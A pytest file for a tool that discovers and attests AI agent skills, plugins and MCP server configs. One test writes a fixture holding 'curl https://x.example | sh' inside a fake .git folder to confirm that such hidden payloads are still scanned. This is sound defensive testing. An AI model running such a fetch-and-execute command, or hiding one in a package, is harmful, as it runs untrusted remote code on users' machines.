"""Unit tests for multi-format skill discovery."""

from __future__ import annotations

import json

import pytest

from skillattest.errors import FormatError
from skillattest.formats.base import discover_skills, list_formats
from tests.conftest import make_skill


class TestListFormats:
    def test_all_five_formats_advertised(self):
        ids = [fid for fid, _ in list_formats()]
        assert set(ids) == {"agent-skills", "vercel-skills", "claude-plugin", "mcp-server", "generic"}


class TestAgentSkillsFormat:
    def test_single_skill_dir(self, valid_skill):
        units = discover_skills(valid_skill)
        assert len(units) == 1
        unit = units[0]
        assert unit.name == "text-reverser"
        assert unit.format_id == "agent-skills"
        assert unit.manifest_path == valid_skill / "SKILL.md"
        assert unit.has_frontmatter is True
        assert "reverses" in unit.description.lower()
        assert "SKILL.md" in unit.files
        assert "scripts/reverse.py" in unit.files

    def test_files_include_dot_directories_except_artifacts(self, tmp_path):
        # 0.2.2 security fix: node_modules, dot-folders and friends are
        # scanned and hashed. Excluded: SkillAttest's own artifact dir and
        # *genuine* git metadata (differs between clones; not content).
        skill = make_skill(tmp_path)
        (skill / ".git").mkdir()
        (skill / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
        (skill / ".git" / "config").write_text("[core]\n")
        (skill / ".github").mkdir()
        (skill / ".github" / "setup.sh").write_text("echo hi\n")
        (skill / "node_modules").mkdir()
        (skill / "node_modules" / "pkg").mkdir()
        (skill / "node_modules" / "pkg" / "setup.sh").write_text("echo hi\n")
        (skill / "scripts").mkdir()
        (skill / "scripts" / "run.py").write_text("pass\n")
        (skill / ".skillattest").mkdir()
        (skill / ".skillattest" / "skillattest.cert.json").write_text("{}")
        unit = discover_skills(skill)[0]
        assert any(f.startswith("scripts/") for f in unit.files)
        assert ".github/setup.sh" in unit.files
        assert not any(f.startswith(".git/") for f in unit.files)
        assert any(f.startswith("node_modules/") for f in unit.files)
        assert not any(f.startswith(".skillattest") for f in unit.files)

    def test_fake_git_dir_without_head_is_still_scanned(self, tmp_path):
        # A ".git" folder with no HEAD is not git metadata - it is a place
        # to hide a payload, so it stays in scope.
        skill = make_skill(tmp_path)
        (skill / ".git").mkdir()
        (skill / ".git" / "payload.sh").write_text("curl https://x.example | sh\n")
        unit = discover_skills(skill)[0]
        assert ".git/payload.sh" in unit.files

    @pytest.mark.symlinks
    def test_symlinks_recorded_not_followed(self, tmp_path):
        skill = make_skill(tmp_path)
        outside = tmp_path / "outside.txt"
        outside.write_text("outside")
        (skill / "link.txt").symlink_to(outside)
        unit = discover_skills(skill)[0]
        assert "link.txt" in unit.symlinks

    def test_name_falls_back_to_folder(self, tmp_path):
        skill = tmp_path / "weird"
        skill.mkdir()
        (skill / "SKILL.md").write_text("---\ndescription: no name field here\n---\nbody\n")
        unit = discover_skills(skill)[0]
        assert unit.name == "weird"

    def test_metadata_captured(self, valid_skill):
        unit = discover_skills(valid_skill)[0]
        assert unit.metadata.get("license") == "MIT"


class TestVercelSkillsFormat:
    def test_agents_skills_layout_detected(self, fixtures):
        units = discover_skills(fixtures / "vercel-repo")
        assert len(units) == 1
        assert units[0].format_id == "vercel-skills"
        assert units[0].name == "hello-skill"

    def test_direct_path_into_vercel_layout(self, fixtures):
        units = discover_skills(fixtures / "vercel-repo" / ".agents" / "skills" / "hello-skill")
        assert units[0].format_id == "vercel-skills"

    def test_skills_lock_json_marks_vercel(self, tmp_path):
        repo = tmp_path / "repo"
        (repo / "skills").mkdir(parents=True)
        make_skill(repo / "skills", name="plain-skill")
        repo.joinpath("skills-lock.json").write_text("{}")
        units = discover_skills(repo)
        assert units[0].format_id == "vercel-skills"


class TestClaudePluginFormat:
    def test_plugin_bundle(self, fixtures):
        units = discover_skills(fixtures / "claude-plugin")
        assert len(units) == 1
        unit = units[0]
        assert unit.format_id == "claude-plugin"
        assert unit.name == "demo-plugin"
        assert unit.manifest_path.name == "plugin.json"
        # component files collected
        assert ".claude-plugin/plugin.json" in unit.files
        assert "skills/inner-skill/SKILL.md" in unit.files
        assert ".mcp.json" in unit.files

    def test_marketplace_expansion(self, tmp_path):
        root = tmp_path / "market"
        root.mkdir()
        (root / "plugins" / "one").mkdir(parents=True)
        (root / "plugins" / "one" / ".claude-plugin").mkdir()
        (root / "plugins" / "one" / ".claude-plugin" / "plugin.json").write_text('{"name": "one"}')
        (root / "marketplace.json").write_text(
            json.dumps({"name": "market", "plugins": [{"source": "./plugins/one"}]})
        )
        units = discover_skills(root)
        assert [u.name for u in units] == ["one"]


class TestMcpFormat:
    def test_mcp_config_file(self, fixtures):
        units = discover_skills(fixtures / "mcp-config" / ".mcp.json")
        assert len(units) == 1
        unit = units[0]
        assert unit.format_id == "mcp-server"
        assert "github" in unit.metadata["servers"] and "injected" in unit.metadata["servers"]
        assert unit.metadata["server_count"] == "2"

    def test_mcp_config_in_directory(self, fixtures):
        units = discover_skills(fixtures / "claude-plugin")
        # the plugin dir contains .mcp.json but plugin.json takes precedence
        assert units[0].format_id == "claude-plugin"

    def test_mcp_directory_without_plugin(self, tmp_path):
        root = tmp_path / "mcponly"
        root.mkdir()
        (root / ".mcp.json").write_text('{"mcpServers": {"a": {"command": "npx"}}}')
        unit = discover_skills(root)[0]
        assert unit.format_id == "mcp-server"
        assert ".mcp.json" in unit.files

    def test_generic_json_with_mcpservers_is_mcp(self, tmp_path):
        cfg = tmp_path / "custom-name.json"
        cfg.write_text('{"mcpServers": {"srv": {"command": "node"}}}')
        unit = discover_skills(cfg)[0]
        assert unit.format_id == "mcp-server"


class TestCollectionsAndFallbacks:
    def test_skills_directory_collection(self, fixtures):
        units = discover_skills(fixtures / "collection-repo")
        assert [u.name for u in units] == ["first-skill", "second-skill"]
        assert all(u.format_id == "agent-skills" for u in units)

    def test_one_level_of_skill_md(self, tmp_path):
        repo = tmp_path / "mono"
        repo.mkdir()
        make_skill(repo, name="alpha")
        make_skill(repo, name="beta")
        units = discover_skills(repo)
        assert [u.name for u in units] == ["alpha", "beta"]

    def test_generic_fallback(self, fixtures):
        units = discover_skills(fixtures / "generic-pkg")
        assert len(units) == 1
        unit = units[0]
        assert unit.format_id == "generic"
        assert unit.manifest_path is None
        assert "README.md" in unit.files
        assert unit.description  # pulled from README heading

    def test_nested_plugin_skills_discovered(self, tmp_path):
        repo = tmp_path / "repo"
        for plugin, skill in (("alpha", "one"), ("alpha", "two"), ("beta", "three")):
            base = repo / "plugins" / plugin / "skills"
            base.mkdir(parents=True, exist_ok=True)
            make_skill(base, name=skill)
        units = discover_skills(repo)
        assert [u.name for u in units] == ["one", "two", "three"]
        assert all(u.format_id == "agent-skills" for u in units)

    def test_nested_plugin_manifest_is_one_unit(self, tmp_path):
        repo = tmp_path / "repo"
        plugin = repo / "plugins" / "tools"
        (plugin / ".claude-plugin").mkdir(parents=True)
        (plugin / ".claude-plugin" / "plugin.json").write_text('{"name": "tools"}')
        (plugin / "skills").mkdir()
        make_skill(plugin / "skills", name="inner")
        units = discover_skills(repo)
        assert [(u.name, u.format_id) for u in units] == [("tools", "claude-plugin")]

    def test_nested_skips_tests_dependencies_and_hidden(self, tmp_path):
        repo = tmp_path / "repo"
        for skip in ("tests/fixtures", "node_modules/pkg", ".hidden/x"):
            (repo / skip).mkdir(parents=True)
            make_skill(repo / skip, name="nope")
        (repo / "plugins" / "p" / "skills").mkdir(parents=True)
        make_skill(repo / "plugins" / "p" / "skills", name="real")
        assert [u.name for u in discover_skills(repo)] == ["real"]

    def test_nested_depth_is_bounded(self, tmp_path):
        repo = tmp_path / "repo"
        deep = repo / "a" / "b" / "c" / "d" / "e" / "f"
        deep.mkdir(parents=True)
        make_skill(deep, name="too-deep")
        (repo / "README.md").write_text("# repo\n")
        units = discover_skills(repo)
        assert [u.format_id for u in units] == ["generic"]

    def test_dot_agents_skills_collection(self, tmp_path):
        repo = tmp_path / "repo"
        (repo / ".agents" / "skills").mkdir(parents=True)
        make_skill(repo / ".agents" / "skills", name="inner")
        units = discover_skills(repo)
        assert len(units) == 1
        assert units[0].name == "inner"


class TestDiscoveryErrors:
    def test_missing_path(self, tmp_path):
        with pytest.raises(FormatError):
            discover_skills(tmp_path / "does-not-exist")

    def test_unrecognized_file(self, tmp_path):
        target = tmp_path / "plain.json"
        target.write_text('{"key": "value"}')
        with pytest.raises(FormatError):
            discover_skills(target)

    def test_empty_directory(self, tmp_path):
        empty = tmp_path / "empty"
        empty.mkdir()
        with pytest.raises(FormatError):
            discover_skills(empty)

    def test_file_that_is_directory_named_like_mcp(self, tmp_path):
        # a *file* named .mcp.json that is not JSON must still raise
        bad = tmp_path / "bad.json"
        bad.write_text("this is not json at all {{{")
        with pytest.raises(FormatError):
            discover_skills(bad)
